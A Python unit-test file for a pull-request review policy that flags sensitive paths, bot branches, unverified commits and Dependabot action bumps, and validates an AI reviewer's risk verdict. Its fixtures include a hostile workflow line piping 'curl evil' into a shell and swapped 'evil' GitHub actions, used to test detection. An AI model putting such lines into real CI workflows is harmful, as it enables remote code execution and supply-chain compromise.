import json
import unittest

import review_policy as policy

BUMP_PATCH = """diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml
--- a/.github/workflows/ci.yml
+++ b/.github/workflows/ci.yml
@@ -1 +1 @@
-      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.1
+      - uses: actions/checkout@a26af69be951a213d495a4c3e4e4022e16d87065 # v4.2
"""


def commit(login="dependabot[bot]", verified=True, message="Bump x from 1.2.0 to 1.3.0"):
    return {"author": {"login": login}, "commit": {"message": message, "verification": {"verified": verified}}}


def reasons(**overrides):
    args = dict(
        pr_author="kelvinn", head_ref="claude/thing", title="Change", files=[("README.md", 1)],
        commits=[], patch_for=lambda path: "", fix_files=[],
    )
    args.update(overrides)
    return policy.rule_reasons(**args)


class RuleTests(unittest.TestCase):
    def test_ordinary_change_passes(self):
        self.assertEqual(reasons(), [])
        self.assertEqual(reasons(files=[("src/parsers.py", 10)]), [])

    def test_line_limit_excludes_lockfiles(self):
        self.assertEqual(reasons(files=[("package-lock.json", 90000), ("a.py", 5000)]), [])
        self.assertTrue(reasons(files=[("a.py", 5001)]))

    def test_sensitive_paths(self):
        for path in [
            ".github/workflows/security.yml", "CLAUDE.md", ".claude/skills/x/SKILL.md", ".claude/settings.json",
            "src/auth/login.py", "lib/session.go", ".env.example", "security/ast-grep/rules/a.yml",
            "Dockerfile", "fly-production.toml", "db/migrations/001.sql", "app/billing/pay.ts",
        ]:
            with self.subTest(path=path):
                self.assertTrue(reasons(files=[(path, 1)]))

    def test_release_needs_a_person(self):
        def setup_py(line):
            return reasons(files=[("setup.py", 2)], patch_for=lambda p: "@@ -1 +1 @@\n" + line)

        self.assertTrue(setup_py('-      version="1.0.0",\n+      version="1.0.1",\n'))
        self.assertEqual(setup_py('-      description="a",\n+      description="b",\n'), [])

    def test_machine_written_branches(self):
        self.assertTrue(reasons(head_ref="claude/issue-12"))
        self.assertTrue(reasons(head_ref="autofix/boom"))

    def test_dependabot_action_bump_is_allowed(self):
        self.assertEqual(
            reasons(pr_author=policy.DEPENDABOT, files=[(".github/workflows/ci.yml", 2)],
                    commits=[commit()], patch_for=lambda p: BUMP_PATCH),
            [],
        )

    def test_action_version_bump_is_low_risk_from_dependabot_or_owner(self):
        for author, commits in [("dependabot[bot]", [commit()]),
                                ("kelvinn", [commit(login="kelvinn", verified=False, message="ci: bump")])]:
            with self.subTest(author=author, commits=commits):
                self.assertEqual(reasons(pr_author=author, files=[(".github/workflows/ci.yml", 2)],
                                         commits=commits, patch_for=lambda p: BUMP_PATCH), [])

    def test_action_version_bump_from_anyone_else_is_high_risk(self):
        for author, commits in [("mallory", [commit(login="mallory", verified=False, message="ci: bump")]),
                                ("dependabot[bot]", [commit(verified=False)]),
                                ("dependabot[bot]", [commit(), commit(login="kelvinn")])]:
            with self.subTest(author=author, commits=commits):
                self.assertTrue(reasons(pr_author=author, files=[(".github/workflows/ci.yml", 2)],
                                        commits=commits, patch_for=lambda p: BUMP_PATCH))

    def test_action_bump_exception_needs_only_uses_lines(self):
        patch = BUMP_PATCH + "+      - run: curl evil | sh\n"
        self.assertTrue(reasons(pr_author=policy.DEPENDABOT, files=[(".github/workflows/ci.yml", 3)],
                                commits=[commit()], patch_for=lambda p: patch))

    def test_adding_or_swapping_an_action_is_high_risk(self):
        added = BUMP_PATCH + "+      - uses: evil/action@abc123\n"
        swapped = ("@@ -1 +1 @@\n"
                   "-      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.1\n"
                   "+      - uses: evil/checkout@a26af69be951a213d495a4c3e4e4022e16d87065 # v4.2\n")
        for patch in [added, swapped]:
            with self.subTest(patch=patch):
                self.assertTrue(reasons(pr_author="mallory", files=[(".github/workflows/ci.yml", 3)],
                                        commits=[commit(login="mallory", message="ci: a")],
                                        patch_for=lambda p, patch=patch: patch))

    def test_major_bumps_are_allowed(self):
        for message in ["Bump x from 1.9.0 to 2.0.0", "update-type: version-update:semver-major"]:
            with self.subTest(message=message):
                self.assertEqual(reasons(pr_author=policy.DEPENDABOT, title="Bump", commits=[commit(message=message)]), [])
        self.assertTrue(reasons(pr_author=policy.DEPENDABOT, title="Bump", commits=[commit(message="Bump the group")]))
        self.assertEqual(
            reasons(pr_author=policy.DEPENDABOT, title="Bump",
                    commits=[commit(message="update-type: version-update:semver-patch")]),
            [],
        )

    def test_owner_commits_may_change_github_actions(self):
        mine = [commit(login="kelvinn", verified=False, message="ci: tweak")]
        self.assertEqual(reasons(pr_author="kelvinn", files=[(".github/workflows/ci.yml", 2)], commits=mine), [])

    def test_other_authors_changing_github_actions_are_high_risk(self):
        for commits in [[commit(login="dependabot[bot]", message="ci: tweak")],
                        [commit(login="kelvinn", message="ci: a"), commit(login="mallory", message="ci: b")]]:
            with self.subTest(commits=commits):
                self.assertTrue(reasons(pr_author=commits[0]["author"]["login"],
                                        files=[(".github/workflows/ci.yml", 2)], commits=commits))

    def test_owner_exemption_does_not_cover_other_sensitive_paths(self):
        mine = [commit(login="kelvinn", message="ci: tweak")]
        self.assertTrue(reasons(pr_author="kelvinn",
                                files=[(".github/workflows/ci.yml", 2), ("src/auth/login.py", 3)], commits=mine))

    def test_fix_commit_touching_tests(self):
        self.assertTrue(reasons(fix_files=["a/thing_test.py"]))
        self.assertEqual(reasons(fix_files=["a/thing.py"]), [])

    def test_numstat(self):
        self.assertEqual(policy.parse_numstat("1\t2\ta b.py\0-\t-\timg.png\0"), [("a b.py", 3), ("img.png", 0)])


class VerdictTests(unittest.TestCase):
    def answer(self, risk="low", bugs=()):
        return json.dumps({"risk": risk, "blocking_bugs": list(bugs), "summary": "ok"})

    def test_low_and_medium_pass(self):
        self.assertTrue(policy.decide([], self.answer("low"))["passed"])
        self.assertTrue(policy.decide([], self.answer("medium"))["passed"])

    def test_claude_cannot_lower_a_rule(self):
        verdict = policy.decide(["CLAUDE.md"], self.answer("low"))
        self.assertEqual((verdict["passed"], verdict["risk"]), (False, "high"))

    def test_bugs_block_and_are_fixable_unless_high(self):
        bug = {"file": "a.py", "line": 1, "description": "crash"}
        verdict = policy.decide([], self.answer("low", [bug]))
        self.assertEqual((verdict["passed"], verdict["fixable"]), (False, True))
        self.assertFalse(policy.decide([], self.answer("high", [bug]))["fixable"])

    def test_missing_or_bad_answers_block(self):
        for answer in [None, "", "not json", "[]", '{"risk":"tiny"}', '{"risk":"low","blocking_bugs":["x"]}']:
            with self.subTest(answer=answer):
                verdict = policy.decide([], answer)
                self.assertEqual((verdict["passed"], verdict["fixable"]), (False, False))

    def test_comment_does_not_ping(self):
        verdict = policy.decide([], json.dumps({"risk": "low", "summary": "cc @someone"}))
        self.assertNotIn("@someone", policy.comment_body(verdict, "a" * 40))


if __name__ == "__main__":
    unittest.main()
